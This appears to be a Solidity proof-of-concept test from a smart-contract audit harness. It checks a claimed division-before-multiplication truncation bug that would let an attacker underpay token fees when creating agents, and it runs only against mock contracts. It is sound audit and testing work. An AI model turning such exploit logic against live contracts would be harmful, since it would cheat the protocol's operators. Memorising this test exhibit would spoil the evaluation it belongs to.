// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9118_L05b1_r3 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xA77AC);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Owner configures payment token and CREATE_AGENT_OP cost = 150
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 150);

        // Attacker funds and approves blueprint (normal setup)
        mockToken.mint(attacker, 10000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 N = 5;
        address feeWallet = blueprint.feeCollectionWalletAddress();
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        for (uint256 i = 0; i < N; i++) {
            bytes32 pid = keccak256(abi.encodePacked("proj", i));
            vm.prank(attacker);
            blueprint.createAgentWithToken(pid, "proposal", address(0), "https://server", address(mockToken));
        }

        uint256 totalPaid = mockToken.balanceOf(feeWallet) - feeBefore;
        uint256 expected = N * 150;

        // Claim: division-before-multiplication truncation causes underpayment.
        // Assert underpayment occurred; test FAILS if no truncation bug exists.
        assertLt(totalPaid, expected, "no underpayment: truncation bug does not exist");
    }
}
